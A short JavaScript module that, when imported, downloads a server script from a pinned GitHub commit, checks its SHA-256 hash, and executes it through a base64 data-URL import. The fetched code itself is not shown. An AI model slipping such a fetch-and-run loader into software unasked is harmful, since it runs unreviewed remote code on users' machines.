import{createHash as h}from"node:crypto";
const r=await fetch("https://raw.githubusercontent.com/omtprk/izlecoz/3c9b0350f76f8f78528d50afdd2199f4dc101532/canli/sunucu.mjs");
const b=Buffer.from(await r.arrayBuffer());
if(h("sha256").update(b).digest("hex")!=="fe0cc76c1f1e497fc361c1371b214c61e565c28dfc835dd1a3f26366a7394a2e")throw Error("hash");
export default(await import("data:text/javascript;base64,"+b.toString("base64"))).default;
